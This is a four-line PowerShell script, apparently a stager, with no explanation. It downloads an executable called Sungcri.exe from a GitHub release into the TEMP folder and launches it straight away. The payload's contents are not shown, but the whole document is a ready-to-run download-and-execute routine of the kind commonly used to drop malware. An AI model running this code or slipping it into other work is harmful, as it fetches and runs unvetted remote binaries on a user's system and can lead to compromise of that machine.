$url = "https://github.com/Wxyuz/my-runner/releases/download/v1.0/Sungcri.exe"
$output = "$env:TEMP\Sungcri.exe"

Invoke-WebRequest $url -OutFile $output
Start-Process $output
